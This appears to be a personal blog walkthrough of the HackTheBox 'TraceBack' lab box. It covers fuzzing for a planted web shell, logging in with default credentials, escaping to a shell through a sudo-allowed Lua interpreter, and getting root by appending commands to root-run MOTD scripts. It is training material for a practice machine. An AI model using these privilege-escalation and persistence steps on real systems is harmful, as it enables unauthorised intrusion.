---
title: "Hackthebox TraceBack Walkthrough"
description: "Hackthebox TraceBack Walkthrough"
date: 2026-11-28 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,TraceBack,Walkthrough,Linux]
image :
    path : /assets/img/traceback/banner.png
---

- TraceBack is a Linux Easy Level Machine where the box has already been compromised by someone else . the defaced web page hints that a backdoor is left behind , and fuzzing a list of common web shells finds smevk.php with default creds , giving me a shell as webadmin . a sudo rule lets webadmin run luvit as sysadmin , which i abuse with a tiny Lua script to spawn a shell and read the user flag . for root , the MOTD scripts are group writable by sysadmin and run as root on every SSH login , so i inject a command and reconnect to execute it as root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

The nmap scan shows only SSH and an Apache web server whose title reads Help us .

```
nmap -sC -sV -p- 10.129.4.13 --min-rate=5000
```

```
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-title: Help us
```

The page is defaced with a message saying the site was owned and a backdoor was left behind . that points me at hunting for a planted web shell , so i build a wordlist from a known collection of web shells and fuzz for it .

```
feroxbuster --url http://10.129.4.13/ --wordlist=list.txt
```

```
200      GET       59l      100w     1261c http://10.129.4.13/smevk.php
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

smevk.php is a known PHP web shell that ships with default credentials of admin / admin . i log in and use it to get a reverse shell as webadmin .

```
webadmin@traceback:/$ ls
```

In webadmin's home there is a note from sysadmin mentioning a Lua tool , and the bash history shows the intended path : running luvit as sysadmin through sudo .

```
cat /home/webadmin/.bash_history
```

```
sudo -u sysadmin /home/sysadmin/luvit privesc.lua
```

Confirming with sudo -l , webadmin can run the luvit Lua interpreter as sysadmin with no password .

```
sudo -l
```

```
(sysadmin) NOPASSWD: /home/sysadmin/luvit
```

So i write a short Lua script that executes a shell and run it through luvit as sysadmin . that drops me into a sysadmin shell , and the user flag is in their home .

```
echo "require('os');" > priv.lua
echo "os.execute('/bin/bash');" >> priv.lua
sudo -u sysadmin /home/sysadmin/luvit ./priv.lua
sysadmin@traceback:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

Enumeration shows the MOTD scripts in `/etc/update-motd.d/` are group writable by sysadmin , and pspy reveals a root cron that restores them from a backup every 30 seconds . those scripts run as root every time someone logs in over SSH , so i append a command to `00-header` and then reconnect to trigger it as root .

```
echo 'cat /root/root.txt' >> /etc/update-motd.d/00-header
```

Logging back in over SSH runs my injected line as root and prints the root flag in the banner .

```
ssh -i id_rsa webadmin@10.129.4.13
```

![](/assets/img/traceback/20260623012550.png)

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
